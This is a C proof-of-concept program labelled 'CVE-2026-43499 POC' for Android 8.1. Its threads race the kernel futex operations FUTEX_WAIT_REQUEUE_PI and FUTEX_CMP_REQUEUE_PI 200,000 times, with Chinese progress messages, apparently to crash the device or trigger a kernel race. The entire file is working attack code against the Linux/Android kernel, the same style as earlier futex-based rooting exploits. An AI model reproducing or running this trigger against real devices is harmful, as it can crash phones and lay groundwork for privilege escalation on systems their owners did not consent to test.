#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <pthread.h>
#include <sys/syscall.h>
#include <linux/futex.h>
#include <sys/time.h>
#include <errno.h>

#ifndef __NR_futex
#if defined(__aarch64__)
#define __NR_futex 98
#elif defined(__arm__) || defined(__thumb__)
#define __NR_futex 240
#else
#define __NR_futex SYS_futex
#endif
#endif

#ifndef FUTEX_WAIT_REQUEUE_PI
#define FUTEX_WAIT_REQUEUE_PI 11
#endif
#ifndef FUTEX_CMP_REQUEUE_PI
#define FUTEX_CMP_REQUEUE_PI 12
#endif

static int uaddr1 = 0;
static int uaddr2 = 0;

static long sys_futex(void *addr1, int op, int val1, const struct timespec *timeout, void *addr2, int val3) {
    return syscall(__NR_futex, addr1, op, val1, timeout, addr2, val3);
}

void* waiter_func(void* arg) {
    struct timespec ts = { .tv_sec = 0, .tv_nsec = 50000000 };
    sys_futex(&uaddr1, FUTEX_WAIT_REQUEUE_PI, 0, &ts, &uaddr2, 0);
    return NULL;
}

void* requeue_func(void* arg) {
    usleep(500);
    sys_futex(&uaddr1, FUTEX_CMP_REQUEUE_PI, 1, 0, &uaddr2, uaddr1);
    return NULL;
}

int main() {
    printf("[+] CVE-2026-43499 POC (Compiled for Android 8.1 API 27)\n");
    printf("[+] Syscall futex ID: %d\n", __NR_futex);
    printf("[+] POC 运行中...\n");
    
    for (int i = 1; i <= 200000; i++) {
        pthread_t t1, t2;
        uaddr1 = 0;
        uaddr2 = 0;
        pthread_create(&t1, NULL, waiter_func, NULL);
        pthread_create(&t2, NULL, requeue_func, NULL);
        pthread_join(t1, NULL);
        pthread_join(t2, NULL);
        
        if (i % 1000 == 0) {
            printf("[*] 已尝试 %d 次竞争条件...\n", i);
        }
    }
    printf("[-] 循环完成，设备未崩溃。\n");
    return 0;
}
